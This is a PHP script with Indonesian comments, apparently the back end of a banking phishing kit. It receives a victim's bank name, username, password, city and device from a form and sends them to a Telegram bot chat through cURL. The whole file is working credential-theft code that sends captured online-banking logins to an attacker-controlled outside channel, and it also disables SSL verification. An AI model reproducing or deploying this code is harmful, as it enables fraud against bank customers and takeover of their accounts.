<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia
include "./send.php";


// Ambil data dari POST request
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $bank = isset($_POST['bank']) ? $_POST['bank'] : '';
    $userName = isset($_POST['userName']) ? $_POST['userName'] : '';
    $password = isset($_POST['password']) ? $_POST['password'] : '';
    $kota = isset($_POST['kota']) ? $_POST['kota'] : '';
    $device = isset($_POST['device']) ? $_POST['device'] : '';
    
    // Validasi data yang diperlukan
    if (empty($bank) || empty($userName) || empty($password)) {
        echo "Data tidak lengkap";
        exit;
    }
    
    // Format pesan yang akan dikirim ke Telegram
    $message = "=== LAPORAN BANK LAIN ===\n";
    $message .= "Bank: " . htmlspecialchars($bank) . "\n";
    $message .= "Username: " . htmlspecialchars($userName) . "\n";
    $message .= "Password: " . htmlspecialchars($password) . "\n";
    $message .= "Kota: " . htmlspecialchars($kota) . "\n";
    $message .= "Device: " . htmlspecialchars($device) . "\n";
    
    // Mengirim pesan ke Telegram menggunakan cURL
    $url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage";
    $data = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'HTML' // Opsional, bisa diganti 'Markdown'
    ];
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false); // Hanya untuk pengembangan, jika produksi sebaiknya diaktifkan
    
    $response = curl_exec($ch);
    if (curl_errno($ch)) {
        echo 'Error:' . curl_error($ch);
    } else {
        echo "Pesan berhasil dikirim!";
    }
    curl_close($ch);
} else {
    echo "Metode request tidak valid.";
}
?>